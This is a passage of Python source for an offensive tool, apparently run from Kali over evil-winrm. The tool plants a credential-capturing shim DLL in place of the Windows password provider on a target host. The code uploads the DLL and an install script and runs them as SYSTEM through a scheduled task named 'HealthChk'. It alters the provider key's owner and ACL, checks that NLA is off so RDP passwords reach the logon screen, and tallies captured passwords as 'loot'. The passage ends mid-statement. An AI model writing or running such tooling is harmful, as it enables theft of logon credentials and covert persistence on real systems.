    return [path for path, flag in zip(paths, flags) if flag == 'true']


def parse_tasks(out, tasks):
    """{task: True/False}; None = not read."""
    return {task: (values[-1].lower() == 'true' if values else None)
            for task in tasks for values in [tagged(out, f'TASKQ|{task}')]}


def parse_holders(out):
    """Processes holding cplog2.dll (tasklist /m). None = not read."""
    holders = [f'{m.group(1)} (PID {m.group(2)})' for row in out.splitlines()
               for m in [re.match(r'^(\S+\.exe)\s+(\d+)\s+.*cplog2\.dll', row.strip(), re.I)] if m]
    if holders:
        return holders
    low = out.lower()
    if 'no tasks are running' in low or ('image name' in low and 'modules' in low):
        return []
    return None


def parse_cert(out):
    """Occurrences of the tool certificate in Root and TrustedPublisher; None = not read."""
    values = tagged(out, 'CERT')
    return int(values[-1]) if values and re.fullmatch(r'\d+', values[-1]) else None


def loot_count():
    """Number of password entries in cp.log, counted on the host (the file is not
    transferred: it is not size-limited). Same rule as cp-log: a pass-submit line
    (typed) or a pass line without the sentinel values '@@D...' and '<empty>'
    (auto-logon). None = not read."""
    cmd = ps_cmd([
        "try { 'LOOT|' + (Select-String -LiteralPath '" + CP_LOG + "' -Pattern "
        "'CAP\\|pass-submit\\||CAP\\|pass\\|(?!@@D|<empty>)' -ErrorAction Stop | "
        "Measure-Object).Count } catch { 'LOOT|err' }"])
    # A dead transport ends the run here (winrm has printed its last line): to go on
    # without an answer would print a second last line.
    out = winrm([cmd])
    values = tagged(out, 'LOOT')
    return int(values[-1]) if values and re.fullmatch(r'\d+', values[-1]) else None


def host_lines(out):
    """Lines of the host output without the evil-winrm banner, empty lines and 'START'."""
    lines = []
    for line in out.splitlines():
        text = line.strip(' \t\r\x01\x02')
        if not text or text == 'START' or '\x01\x02' in line \
                or text.lower().startswith(_WINRM_NOISE):
            continue
        lines.append(text)
    return lines


# --- reports of the host scripts ('key: value', the last line 'exit: N') -------

def read_report(path):
    return host_lines(winrm([ps_report(path)]))


def wait_report(path):
    """Poll the report up to REPORT_WAIT seconds. The report is ready when it has a
    'result:' line. None = not received."""
    started = time.time()
    deadline = started + REPORT_WAIT
    polls = 0
    while True:
        time.sleep(REPORT_POLL)
        lines = read_report(path)
        polls += 1
        gone = time.time() - started
        if any(re.match(r'result\s*:', line, re.I) for line in lines):
            dbg(f"  poll {polls}: the report is there, {gone:.0f} s after the task was started")
            return lines
        if time.time() >= deadline:
            dbg(f"  poll {polls}: no report within {REPORT_WAIT} s - given up")
            return None
        dbg(f"  poll {polls}: no report yet, {gone:.0f} s after the task was started, "
            f"{deadline - time.time():.0f} s left")


def parse_report(lines):
    """Lines 'key: value' -> dict with lower-case keys."""
    report = {}
    for line in lines:
        m = re.match(r'^([A-Za-z][A-Za-z0-9 _]*?)\s*:\s*(.*)$', line)
        if m:
            report.setdefault(m.group(1).lower(), m.group(2).strip())
    return report


def report_exit(report, default):
    m = re.search(r'\d+', report.get('exit') or '')
    return int(m.group()) if m else default


def report_problems(lines):
    """Lines 'reason: problem: ...' - what the script itself counted as a problem."""
    return [line for line in lines if re.match(r'reason\s*:\s*problem\s*:', line, re.I)]


def report_files_left(report):
    """'files left' of the report as a list of paths."""
    text = (report.get('files left') or '').strip()
    if not text or text.lower() == 'none':
        return []
    return [part.strip() for part in re.split(r';', text) if part.strip()]


def parse_report_holders(lines):
    """Line 'holders: path=process:PID;...' of the report - holders of cplog2.dll seen
    by the script itself. None = no such line."""
    values = [line.split(':', 1)[1].strip() for line in lines if re.match(r'holders\s*:', line, re.I)]
    if not values:
        return None
    found = []
    for part in re.split(r';', values[-1]):
        part = part.strip()
        if part:
            m = re.match(r'.*?=([^:=]+):(\d+)$', part)
            found.append(f'{m.group(1)} (PID {m.group(2)})' if m else part)
    return found


# --- host state and cleanup ----------------------------------------------------

def show(value):
    return '<not read>' if value is None else (value or '<empty>')


def backups_line(backups):
    """The parsed backups in one line - for the transparent mode."""
    if backups['value'] is None:
        return 'not read'
    return (f"cp_real.txt = {show(' | '.join(backups['value']))}; owner backup "
            f"{'read' if backups['owner'] else 'not read'}; ACL backup "
            f"{'read' if backups['acl'] else 'not read'}")


def sessions_line(rows):
    """The parsed sessions in one line - for the transparent mode."""
    if rows is None:
        return 'not read'
    return '; '.join(f"{row[1]} (ID {row[0]}, {row[3]})" for row in rows) or 'none'


def print_key_snapshot(state):
    dbg(f"parsed key: {show(state['value'])} {show(state['kind'])}, "
        f"owner {show(state['owner'])}")


def show_task_info(task):
    """State of a scheduled task - to explain a missing report."""
    out = winrm([ps_task_info(task)])
    fields = []
    for key in ('Status', 'Last Run Time', 'Last Result', 'Next Run Time'):
        m = re.search(rf'^[ \t]*{re.escape(key)}:[ \t]*(.*)$', out, re.M)
        if m and m.group(1).strip():
            fields.append(f"{key}={m.group(1).strip()}")
    dbg(f"  task {task}: " + (", ".join(fields) if fields else "no details (no task or no transport)"))


def host_cleanup(remove=(), verify=ARTIFACT_FILES, tasks=()):
    """Cleanup on the host in one session: tasks (delete), files (delete), verification.
    Returns (left, tasks): left - existing files of verify (None = not read),
    tasks - {task: True/False/None} after the deletion."""
    cmds = []
    if tasks:
        cmds.append(ps_tasks(tasks, delete=True))
    cmds.append(ps_remove(remove, verify) if remove else ps_files(verify))
    out = winrm(cmds)
    left, state = parse_files(out, list(verify)), parse_tasks(out, list(tasks))
    dbg('  cleanup: ' + ('files not read' if left is None else ', '.join(base(path) for path in left)
                         or 'no file left') + '; tasks: '
        + (', '.join(f'{task}={str(on).lower()}' for task, on in state.items()) or 'none'))
    return left, state


def sddl_owner(sddl):
    """Owner SID of the O: section (None = no section)."""
    m = re.match(r'\s*O:(.*?)(?=[OGDS]:|$)', sddl or '', re.S)
    return m.group(1) if m else None


def sddl_aces(sddl):
    """Set of ACEs of the DACL section, normalised (upper case, Allow type dropped) so
    that '(A;;KR;;;SY)' and '(;;KR;;;SY)' are equal. None = not read or malformed."""
    if not sddl:
        return None
    m = re.search(r'D:[A-Z]*', sddl)
    if not m:
        return set()
    aces, rest = set(), sddl[m.end():]
    while rest.startswith('('):
        end = rest.find(')')
        if end < 0:
            return None
        aces.add(re.sub(r'^\(A;', '(;', rest[:end + 1].upper()))
        rest = rest[end + 1:]
    return aces


def owner_sid(owner):
    """Owner name, SID or SDDL alias -> SID (unknown: as is, upper case)."""
    text = (owner or '').strip()
    for known, sid in OWNER_NAMES.items():
        if known.lower() == text.lower():
            return sid
    return SID_ALIASES.get(text.upper(), text.upper())


def owner_name(owner):
    return SID_NAMES.get(owner_sid(owner), owner)


def same_owner(current, expected):
    return bool(current) and owner_sid(current) == owner_sid(expected)


def has_deploy_ace(aces):
    """The install signature is still in the DACL: SYSTEM FullControl without inheritance."""
    return any(DEPLOY_ACE.match(ace) for ace in aces or [])


def system_aces(aces, inheritable):
    """SYSTEM entries that act on the key itself (no IO flag) or on child objects
    (CI / OI)."""
    found = []
    for ace in aces or []:
        m = ACE_FIELDS.match(ace)
        if m and m.group(2).upper() in SYSTEM_SIDS:
            flags = m.group(1).upper()
            if ('CI' in flags or 'OI' in flags) if inheritable else 'IO' not in flags:
                found.append(ace)
    return found


def repair_aces(aces):
    """Result of the point repair of the DACL (no DACL backup): the install signature
    is dropped; if SYSTEM then has no plain entry, (A;;KR;;;SY) is added, if it has no
    inheritable entry, (A;CIIO;GR;;;SY). No signature - the DACL is not changed.
    None = the DACL was not read."""
    if aces is None:
        return None
    kept = [ace for ace in aces if not has_deploy_ace([ace])]
    if len(kept) == len(aces):
        return set(aces)
    if not system_aces(kept, inheritable=False):
        kept.append(ACE_SYSTEM_READ)
    if not system_aces(kept, inheritable=True):
        kept.append(ACE_SYSTEM_READ_INHERIT)
    return set(kept)


def backup_value(lines):
    """What goes back into the key from the lines of cp_real.txt.

    Line 1 - load path for the shim, line 2 - type of the original value, line 3 -
    the original value as it was (it is written back). An old single-line backup
    (expanded path): value = line 1, type by the presence of '%'.
    value None - the backup is missing, empty or unusable (note says why)."""
    rows = [line.strip() for line in lines or []]
    first = rows[0] if rows else ''
    if not first:
        return {'value': None, 'kind': '', 'note': 'no backup or it is empty', 'has_file': False}
    if len(rows) >= 3:
        value, kind = rows[2], rows[1]
    else:
        value, kind = first, rows[1] if len(rows) >= 2 else ''
    note = ''
    if not value:
        note = 'the backup value is empty'
    elif 'cplog' in value.lower():
        note = 'the backup points at the shim'
    elif not kind:
        kind = 'REG_EXPAND_SZ' if '%' in value else 'REG_SZ'
    else:
        kind = norm_kind(kind)
        if kind not in ('REG_SZ', 'REG_EXPAND_SZ'):
            note, kind = 'unknown type in the backup', ''
    return {'value': None if note else value, 'kind': kind, 'note': note, 'has_file': True}


def expected_state(backups, cur=None, trap=True):
    """What the key must be after the rollback (rules of cp_rollback_all.ps1).

    cur - the key before the run; trap - the trap is on the host (the key points at
    the shim or any cplog*.dll lies on disk). Value: while the trap exists - from
    cp_real.txt (line 3; in an old single-line backup - line 1); no backup, unusable
    or pointing at the shim - factory; the DLL of the backup is missing on the host -
    factory too (forced: the script substitutes it and reports a problem). No trap -
    the backups are leftovers of an older cycle and do not change the key. A
    third-party provider is not touched. DACL and owner come from the backups, also
    only while the trap exists (repair=False); otherwise a point repair (repair=True):
    the install signature is dropped, the plain and inheritable read entries of
    SYSTEM are restored, owner SYSTEM becomes TrustedInstaller, any other stays."""
    text = (cur['value'] or '').strip() if cur else ''
    cur_kind = norm_kind(cur['kind']) if cur else None
    third = bool(text) and not is_trap_value(text) \
        and not re.search(r'credprovs\.dll$', text, re.I)
    backup = backup_value(backups['value'])
    forced = untouched = False
    if third:
        value, kind = cur['value'], cur_kind
        source = 'third-party provider, not touched'
    elif not trap and backup['has_file']:
        untouched = True
        value, kind = cur['value'], cur_kind
        source = 'not changed (no trap, the backups are leftovers of an older cycle)'
    elif trap and backup['value'] is not None:
        if backups['target'] is False:
            forced, value, kind = True, FACTORY_VALUE, FACTORY_KIND
            source = 'factory (the DLL of the backup is missing on the host)'
        else:
            value, kind = backup['value'], backup['kind']
            source = 'from the backup cp_real.txt'
    else:
        value, kind = FACTORY_VALUE, FACTORY_KIND
        source = 'factory (' + backup['note'] + ')'
    acl = (backups['acl'] or '') if trap else ''
    owner = (backups['owner'] or '').strip() if trap else ''
    aces = sddl_aces(acl) if acl.strip() else None
    before_aces = sddl_aces(cur['sddl']) if cur else None      # DACL before the run
    if aces:
        repair = False                       # DACL - from the backup cp_acl_backup.txt
        acl_owner = sddl_owner(acl)
        if not owner and acl_owner and owner_sid(acl_owner) != owner_sid('SY'):
            owner = acl_owner                # owner from the SDDL backup, if it is not SYSTEM
    else:
        repair = True                        # point repair by the DACL before the run
        aces = repair_aces(before_aces)
        if not owner:
            owner = (cur['owner'] or '') if cur else ''
            if owner_sid(owner) == owner_sid('SY'):   # SYSTEM -> TrustedInstaller, others stay
                owner = FACTORY_OWNER
    return {'value': value, 'kind': kind, 'source': source, 'forced': forced, 'third': third,
            'untouched': untouched, 'acl_read': backups['acl'] is not None, 'repair': repair,
            'owner': owner_name(owner or FACTORY_OWNER), 'aces': aces, 'before_aces': before_aces}


def same_path(value, path):
    """The key value names exactly this file (case-insensitive, any slashes)."""
    return bool(value) and value.strip().replace('/', '\\').lower() == path.lower()


def retained_files(value, left):
    """Files the cleanup of the orchestrator must not delete (same rules as the script):
    the file the key points at is never deleted; cp_real.txt is deleted only when all
    cplog*.dll are gone. value None - the key was not read: it may point at any shim,
    so no cplog*.dll is touched. left - existing files of ARTIFACT_FILES
    (None = not read: anything may be on disk)."""
    files = list(ARTIFACT_FILES) if left is None else list(left)
    kept = {path for path in files
            if path in CPLOG_DLLS and (value is None or same_path(value, path))}
    if any(path in CPLOG_DLLS for path in files):
        kept.add(BACKUP_VALUE)
    return kept


def norm_kind(kind):
    """REG_SZ | REG_EXPAND_SZ - however the type is spelled (reg.exe, GetValueKind, report)."""
    text = (kind or '').strip().upper()
    if text in ('STRING', 'REG_SZ'):
        return 'REG_SZ'
    if text in ('EXPANDSTRING', 'REG_EXPAND_SZ'):
        return 'REG_EXPAND_SZ'
    return text or None


def is_trap_value(value):
    r"""The key value points at the shim (...\cplog*.dll)."""
    return bool(value) and bool(re.search(r'\\cplog[^\\]*\.dll$', value.strip(), re.I))


# --- cp-trap -------------------------------------------------------------------

# Exit codes of the install script cp_mode3c.ps1. 1-5 and 9 stop before the key is changed
# (ABORT); 6-8 stop after the backups (FAIL: owner, DACL, the DLL or the value may be changed).
HOST_EXIT = {
    1: 'the key was not read', 2: 'the trap is already installed',
    3: 'the source DLL is missing or too small', 4: 'the value of the key is empty or no string',
    5: 'a backup is unusable, stale or not written', 6: 'owner / DACL of the key',
    7: 'copy of the DLL', 8: 'value of the key', 9: 'the load path of the real provider is missing',
}
OWN_INSTALL = (DEPLOY_REPORT,) + TRAP_UPLOADS          # what cp-trap uploads and writes
NAMES_INSTALL = tuple(base(path) for path in OWN_INSTALL)
OWN_ROLLBACK = (ROLLBACK_REPORT, ROLLBACK_SCRIPT)      # what cp-rollback uploads and writes
NAMES_ROLLBACK = tuple(base(path) for path in OWN_ROLLBACK)


def key_line(state):
    """Value, type and owner of the provider key on one line."""
    return f"{show(state['value'])}   {show(state['kind'])}   owner {show(state['owner'])}"


def own_cleanup(left, tasks, remove, names):
    """Checks of the cleanup made by this tool itself - its own files and its tasks - as
    items (mark, label, text). left None = the files were not read."""
    items = []
    if left is None:
        items.append(('!', 'own files', 'not read - check C:\\Windows\\Temp by hand'))
    else:
        there = [name for name, path in zip(names, remove) if path in left]
        gone = [name for name, path in zip(names, remove) if path not in left]
        if there:
            items.append(('-', 'own files', 'still on the host: ' + ', '.join(there)
                          + ' - they go with cp-rollback, or delete them by hand'))
        elif gone:
            items.append(('+', 'own files', 'deleted: ' + ', '.join(gone)))
    for task, on in tasks.items():
        if on:
            items.append(('-', 'task ' + task, f'STILL THERE - it would run again at 23:59. '
                          f'Delete it: schtasks /delete /tn {task} /f'))
        elif on is None:
            items.append(('!', 'task ' + task, f'not checked - schtasks /query /tn {task}'))
        else:
            items.append(('+', 'task ' + task, 'deleted: no 23:59 trigger is left'))
    return items


def leftovers(left, skip=(), live=False, holders=None):
    """Files of the tool that are still on the host, each with a mark and the reason - as
    items (mark, path, reason), the most important first. live - the key points at the
    shim (or was not read): then the shim, the backups and cp.log are kept on purpose."""
    items = []
    dll_left = any(path in CPLOG_DLLS for path in left or [])
    for path in left or []:
        if path in skip:
            continue
        rank, mark = 4, '-'
        if path in CPLOG_DLLS:
            rank = 0
            if holders:
                reason = ('the shim, loaded by ' + ', '.join(holders)
                          + ': a logon or lock screen is open. A loaded DLL cannot be deleted '
                          'while that screen is open')
            elif live:
                mark, reason = '!', 'the shim - kept: the key still points at it'
            else:
                reason = 'the shim (removed by cp-rollback)'
        elif path == BACKUP_VALUE:
            rank = 1
            if dll_left:
                mark, reason = '!', ('kept on purpose - never delete it by hand: the loaded '
                                     'shim needs it, without it the logon screen breaks')
            else:
                reason = 'a backup of the key (removed by cp-rollback)'
        elif path in BACKUPS:
            rank = 2
            if live:
                mark, reason = '!', ('kept: the key still points at the shim, cp-rollback '
                                     'needs the backups')
            else:
                reason = 'a backup of the key (removed by cp-rollback)'
        elif path == CP_LOG:
            rank = 3
            if live:
                mark, reason = '!', ('the loot - kept: the key still points at the shim '
                                     '(read it: cp-log)')
            else:
                reason = 'the loot with the captured logons (removed by cp-rollback)'
        else:
            reason = 'a file of the tool (removed by cp-rollback)'
        items.append((rank, mark, path, reason))
    return [(mark, path, reason) for _rank, mark, path, reason in sorted(items, key=str)]


def show_left(items, name='Left on the host'):
    """The files that are still on the host; files with the same mark and reason share
    their reason."""
    if not items:
        emit()
        say('Left on the host: nothing')
        return
    block(name)
    groups = []                        # [mark, reason, [paths]]
    for mark, path, reason in items:
        if groups and groups[-1][0] == mark and groups[-1][1] == reason:
            groups[-1][2].append(path)
        else:
            groups.append([mark, reason, [path]])
    for mark, reason, paths in groups:
        for line in fit(', '.join(paths), first=f"  [{mark}] ", rest='      '):
            emit(line)
        say(reason, first='      ', rest='      ')


def show_removed(found, left, caught=None, own=()):
    """Files this run removed from the host, by role: found before and not there after,
    and the own files of this run (own) that are gone."""
    if found is None or left is None:
        return
    gone = [path for path in found if path not in left]
    gone += [path for path in own if path not in found and path not in left]
    if not gone:
        return
    groups = (
        ('loot', [path for path in gone if path == CP_LOG]),
        ('shim', [path for path in gone if path in CPLOG_DLLS]),
        ('backups', [path for path in gone if path in BACKUPS]),
        ('other files', [path for path in gone
                         if path != CP_LOG and path not in CPLOG_DLLS and path not in BACKUPS]),
    )
    block(f"Removed from the host ({plural(len(gone), 'file')})")
    for label, paths in groups:
        if not paths:
            continue
        names = [base(path) for path in paths]
        if label == 'loot' and caught is not None:
            names = [f'cp.log ({plural(caught, "captured logon")})']
        column(label, ', '.join(names), 12)


def trap_upload_failed(what):
    """An upload did not match its size: the registry is not touched, own files are removed."""
    failure(f"The upload did not arrive: {what} on the host is not complete (3 attempts).",
            "The registry was not touched.")
    left, tasks = host_cleanup(remove=TRAP_UPLOADS, verify=TRAP_UPLOADS)
    block('Cleaned up by this tool')
    for item in own_cleanup(left, tasks, TRAP_UPLOADS, NAMES_INSTALL[1:]):
        check(*item)
    next_steps("retry cp-trap; if it fails again, run it with --debug: the log shows the "
               "sizes the host reported")
    final("TRAP NOT INSTALLED (rc=1). Host: nothing was changed.")
    return 1


def trap_failed(host, why, where=(), alert=None, next_=('retry cp-trap',),
                name='Left on the host - removed by cp-rollback only'):
    """The install did not go through after the uploads: the warning first, then what is
    left and the next step. host - the state of the host for the last line;
    alert - (first line,) of a warning that must be read first."""
    if alert:
        warning(*alert)
        gap()
    failure(why)
    if where:
        block('Where it stopped')
        for line in where:
            say(line, first='  ', rest='    ')
    left, tasks = host_cleanup(remove=OWN_INSTALL, tasks=('HealthChk',))
    block('Cleaned up by this tool')
    for item in own_cleanup(left, tasks, OWN_INSTALL, NAMES_INSTALL):
        check(*item)
    if left is None:
        warning("The files of Temp and System32 were not read - check them by hand: "
                "dir /b C:\\Windows\\Temp")
    else:
        show_left(leftovers(left, OWN_INSTALL), name)
    next_steps(*next_)
    final(f"TRAP NOT INSTALLED (rc=1). Host: {host}.")
    return 1


def trap_interrupted():
    """Ctrl+C after the task start: the 23:59 trigger must not stay. The state of the
    key is unknown - the script may have finished."""
    emit()
    warning("Interrupted: removing task HealthChk, the report and the uploaded files - "
            "otherwise the install repeats itself at 23:59...")
    left, tasks = host_cleanup(remove=OWN_INSTALL, tasks=('HealthChk',))
    block('Cleaned up by this tool')
    for item in own_cleanup(left, tasks, OWN_INSTALL, NAMES_INSTALL):
        check(*item)
    if left is not None:
        show_left(leftovers(left, OWN_INSTALL), 'Left on the host - removed by cp-rollback only')
    next_steps("the install script may have finished: the state of the key is not confirmed - "
               "run cp-rollback")


def cp_trap():
    dll = os.path.join(KALI_DIR, 'cp', 'cplog2_signed.dll')
    script = os.path.join(SCRIPTS_DIR, 'cp_mode3c.ps1')
    for path in (dll, script):
        if not os.path.isfile(path):
            die(f"a file of the tool is missing on Kali: {path}", 1)
    want = os.path.getsize(dll)
    started = time.time()
    head('cp-trap')

    status('reading the provider key and the backups')
    out = winrm([REG_QUERY_INPROC, PS_KEY_ACL, PS_BACKUPS])
    cur = parse_key_state(out)
    backups = parse_backups(out)
    print_key_snapshot(cur)
    dbg("parsed backups: " + backups_line(backups))
    if cur['value'] is None:
        gap()
        failure("The provider key was not read: no connection to the host, or no right to "
                "read it.", "Nothing was changed.")
        next_steps("check the connection and the account (it must be a local administrator "
                   "of the host), then retry: cp-trap")
        final("TRAP NOT INSTALLED (rc=1). Host: nothing was changed.")
        return 1
    if is_trap_value(cur['value']):
        dbg("decision: the key already points at the shim - rc=3, nothing is changed")
        warning("TRAP ALREADY INSTALLED: nothing was changed - the key and the backups are "
                "untouched")
        block('Provider key')
        kv('now', key_line(cur))
        block('Backups for cp-rollback')
        read = [backups['value'], backups['owner'], backups['acl']]
        if None in read:
            marked('!', 'not read: cp_real.txt, cp_owner_backup.txt, cp_acl_backup.txt')
        elif all(read):
            marked('+', 'complete: ' + ', '.join(base(path) for path in BACKUPS))
        else:
            marked('-', f"incomplete: {sum(1 for value in read if value)} of 3 - a rollback "
                       "would restore the factory value, not the original one")
        next_pairs(('read the captured logons', 'cp-log'),
                   ('remove the trap completely', 'cp-rollback'))
        final("TRAP ALREADY INSTALLED (rc=3). Next: cp-log to read the logons, "
              "cp-rollback to remove.")
        return 3
    if not cur['value']:
        dbg("decision: the value of the key is empty - rc=1, nothing is changed")
        failure("The value of the provider key is EMPTY: there is no password provider to "
                "back up.", "Nothing was changed.")
        next_steps("the host is not in a state this tool works with - check the key by hand: "
                   + REG_QUERY_INPROC)
        final("TRAP NOT INSTALLED (rc=1). Host: nothing was changed.")
        return 1
    old = backup_value(backups['value'])
    dbg("decision: " + ("the old backup cp_real.txt stays as it is" if old['has_file']
                         else "no old backup in Temp")
        + " - the install script writes the backups that are missing and stops with exit "
          "code 5 if the old backup does not match the key")
    if old['has_file']:
        warning("A backup of an earlier install is in Temp: cp_real.txt = "
                + (old['value'] or 'unusable - ' + old['note']),
                "It is not overwritten. If it does not match the key, the install script "
                "stops with exit code 5: only the backups stay on the host, cp-rollback "
                "removes them.")

    status('uploading the shim DLL and the install script')
    if not upload('trap_rdp/cp/cplog2_signed.dll', 'C:/Windows/Temp/cplog2_signed.dll'):
        return trap_upload_failed('cplog2_signed.dll')
    if not upload('cp_mode3c.ps1', 'C:/Windows/Temp/cp_mode3c.ps1'):
        return trap_upload_failed('cp_mode3c.ps1')

    try:
        status('installing as SYSTEM by the task HealthChk')
        stale = [DEPLOY_REPORT, ROLLBACK_REPORT]
        left = parse_files(winrm([ps_remove(stale, stale)]), stale)
        if left is None or left:
            return trap_failed('nothing was changed',
                               "The old reports in Temp are not deleted: a fresh report cannot "
                               "be told from an old one. The install was not started.")
        out = winrm([SCHTASKS_DEPLOY])
        dbg(f"{grep_count(out, 'SUCCESS') + grep_count(out, 'УСПЕШНО')} of 2 confirmations "
            "of the task HealthChk")
        lines = wait_report(DEPLOY_REPORT)
        if lines is None:
            show_task_info('HealthChk')
            return trap_failed(
                'the state of the key is UNKNOWN - run cp-rollback',
                f"No report of the install within {REPORT_WAIT} s: the task did not run, or "
                "the script died before it wrote the report.",
                next_=("cp-rollback now: the install may be complete, partial or not begun",
                       "do not delete files in Temp or System32 by hand: a half installed "
                       "shim breaks the logon screen"))
        report = parse_report(lines)
        result = (report.get('result') or '').upper()
        code = report_exit(report, 0)
        dbg(f"decision: the script reports {result or 'no result'} (exit code {code}) - "
            + ("check the result" if result == 'OK' else "the install did not go through"))
        if result in ('ABORT', 'FAIL'):
            # ABORT (codes 1-5, 9) stops before the key is changed; FAIL (6-8) comes after
            # the backups: owner, DACL, DLL or value may already be changed.
            where = [f"install as SYSTEM by the task HealthChk: {result}, exit code {code} of "
                     f"the host script ({HOST_EXIT.get(code, 'unknown code')})"]
            if report.get('reason'):
                where.append('reason: ' + report['reason'])
            if result == 'FAIL' and code >= 6:
                return trap_failed(
                    'cp-rollback is REQUIRED',
                    "The install script on the host stopped with an error.", where,
                    alert=(f"cp-rollback IS REQUIRED: the install stopped after the backups "
                           f"(exit code {code}). The owner and the access rights of the key "
                           "may be changed, the shim may be in System32.",),
                    next_=("cp-rollback: it puts the key back (value, type, owner, DACL) and "
                           "removes the leftovers",
                           "retry cp-trap only after cp-rollback ends with rc=0"))
            return trap_failed(
                'the key was not changed', "The install script on the host stopped.", where,
                next_=("cp-rollback removes the backups that the failed install left",
                       "retry cp-trap only after cp-rollback ends with rc=0"))
        if result != 'OK':
            return trap_failed(
                'the key was not changed' if result == 'DRYRUN-OK'
                else 'the state of the key is UNKNOWN - run cp-rollback',
                f"The install script ended with '{result or 'no result'}' - the trap was "
                "not installed.",
                next_=("run cp-rollback: it removes the leftovers",))

        status('checking the result')
        out = winrm([REG_QUERY_INPROC, PS_KEY_ACL,
                     f'reg query "{REG_RDPTCP}" /v UserAuthentication', PS_BACKUPS])
        after = parse_key_state(out)
        load = parse_backups(out)
        print_key_snapshot(after)
        m = re.search(r'UserAuthentication\s+REG_DWORD\s+(0x\d+)', out)
        nla = m.group(1) if m else '?'
        nla_off = nla == '0x0'
        load_path = ((load['value'] or [''])[0] or '').strip()
        sz = remote_file_size('C:/Windows/System32/cplog2.dll')
        key_ok = is_trap_value(after['value'])
        # Not read is not a state of the host: such items are marked [!], not [-].
        if key_ok:
            key_item = ('+', 'key', 'points at the shim')
        elif after['value'] is None:
            key_item = ('!', 'key', 'not read: the state of the key after the install is not '
                                  'confirmed')
        else:
            key_item = ('-', 'key', f"NOT replaced (now: {show(after['value'])})")
        if sz == want:
            shim_item = ('+', 'shim', f"complete: {sz} bytes, same as the master copy on Kali")
        elif sz is None:
            shim_item = ('!', 'shim', 'not read: the size of the shim on the host is not '
                                     'confirmed')
        else:
            shim_item = ('-', 'shim', f"empty, truncated or different from the master copy: "
                                      f"{sz} bytes, {want} expected")
        checks = [key_item, shim_item]
        # The shim hands line 1 of cp_real.txt to LoadLibraryW as it is: no such file - the
        # real provider is not loaded and the shim recurses (the logon screen breaks).
        if load['load'] is True:
            checks.append(('+', 'real provider', f"{load_path} is in place (the shim loads it)"))
        elif load['load'] is False:
            checks.append(('-', 'real provider',
                           f"MISSING on the host: {load_path or 'line 1 of cp_real.txt is empty'}"
                           " - the shim cannot load it and would recurse"))
        else:
            checks.append(('!', 'real provider', 'not checked - cp_real.txt was not read'))
        if nla_off:
            checks.append(('+', 'NLA', 'not required (UserAuthentication=0): the logon goes '
                                       'through the logon screen'))
        elif nla == '?':
            checks.append(('!', 'NLA', 'not read: whether the logon goes through the logon '
                                       'screen is not confirmed'))
        else:
            checks.append(('!', 'NLA', f"required (UserAuthentication={nla}): the logon screen "
                                       "is usually not shown - the trap will not see the "
                                       "credentials"))

        dbg("parsed: shim " + ('not read' if sz is None else f"{sz} bytes ({want} expected)")
            + f"; NLA UserAuthentication={nla}; the real provider "
            + {True: 'is in place', False: 'is MISSING', None: 'is not checked'}[load['load']])
        weak = [item[1] for item in checks if item[0] in '-!']
        dbg("decision: " + ("every check passed - the trap stays" if key_ok and sz == want
                             and load['load'] is True else
                             f"not verified ({', '.join(weak)}) - automatic cp-rollback at once"))
        if not (key_ok and sz == want and load['load'] is True):
            title("TRAP NOT VERIFIED: the check after the install failed")
            block('Provider key')
            kv('before', key_line(cur))
            kv('now', key_line(after))
            block('Checks after the install')
            for item in checks:
                check(*item)
            gap()
            warning("The key must not point at an incomplete DLL or at a shim without the "
                    "real provider: this tool runs cp-rollback at once. Its result follows.")
            rolled = cp_rollback(nested=True)
            dbg("decision: the automatic rollback " + ("restored the host - retry cp-trap"
                  if rolled == 0 else "did not restore the host - cp-rollback now"))
            # The head of the last line says only what this tool knows: after a rollback
            # that did not restore the host, the trap may still be installed.
            if rolled == 0:
                next_steps("retry cp-trap")
                final("TRAP NOT VERIFIED (rc=1). Host: restored by the automatic rollback. "
                      "Next: retry cp-trap.")
            else:
                next_steps("run cp-rollback now: the automatic rollback did not remove "
                           "everything")
                final("TRAP NOT VERIFIED (rc=1). Host: NOT restored by the automatic "
                      "rollback. Next: cp-rollback now.")
            return 1

        if nla == '?':
            warning("NLA IS NOT READ (UserAuthentication): if it is on, the trap will not see "
                    "the credentials of an RDP client that passes them itself.")
        elif not nla_off:
            warning(f"NLA IS REQUIRED ON THE HOST (UserAuthentication={nla}): the credentials "
                    "go through CredSSP, the logon screen is usually not shown.",
                    "The trap is installed, but it will not see the credentials of an RDP "
                    "client that passes them itself.")
        title(f"TRAP INSTALLED in {round(time.time() - started)} s: the password provider of "
              "the host now points at the shim")
        block('Provider key')
        kv('before', key_line(cur))
        kv('now', key_line(after))
        block('Checks after the install')
        for item in checks:
            check(*item)

        status('cleaning up: the task HealthChk, the report and the uploaded files')
        left, tasks = host_cleanup(remove=OWN_INSTALL, tasks=('HealthChk',))
        have = [path for path in BACKUPS if left and path in left]
        if left is None:
            check('!', 'backups', 'not read - the 3 files below must be in '
                  'C:\\Windows\\Temp')
        elif len(have) == len(BACKUPS):
            check('+', 'backups', 'written for cp-rollback (the 3 files below)')
        else:
            check('!', 'backups', f"incomplete: {len(have)} of {len(BACKUPS)} - a rollback "
                  "would restore the factory value, not the original one")
        items = own_cleanup(left, tasks, OWN_INSTALL, NAMES_INSTALL)
        for item in items:
            check(*item)

        block('Left on the host while the trap is installed')
        if left is None:
            check('!', 'files', 'not read - whether the shim and the backups are in place is '
                  'not confirmed: dir /b C:\\Windows\\Temp')
        else:
            if SHIM_DLL in left:
                check('+', 'shim', f'{SHIM_DLL} - it must stay')
            else:
                check('!', 'shim', f'{SHIM_DLL} is MISSING - it must stay in System32')
            if have:
                check('+' if len(have) == len(BACKUPS) else '!', 'backups',
                      ', '.join(have) + (' - they must stay' if len(have) == len(BACKUPS)
                                     else ' - incomplete'))
            if CP_LOG in left:
                check('i', 'loot', f'{CP_LOG} is already written - there was a logon through '
                      'the screen')
            else:
                check('i', 'loot', f'{CP_LOG} appears after the first logon through the screen')
            others = sorted(set(left) - set(TRAP_RESIDUE) - set(OWN_INSTALL))
            if others:
                check('i', 'other files', ', '.join(others) + ' - left by an earlier run, '
                      'removed by cp-rollback')
        problems = sum(1 for item in items if item[0] == '-')
        warns = sum(1 for item in items if item[0] == '!') + (1 if nla == '?' else 0) \
            + (1 if left is not None and SHIM_DLL not in left else 0)
        if problems:
            next_steps("the trap works. The leftovers go with cp-rollback (it removes the trap "
                       "too), or fix by hand what is marked [-] and [!]")
            final("TRAP INSTALLED, CLEANUP INCOMPLETE: "
                  f"{plural(problems, 'problem')} (rc=1). Fix what is marked [-] and [!].")
            return 1
        next_steps("wait for a NEW logon through the logon screen (a reconnect of an existing "
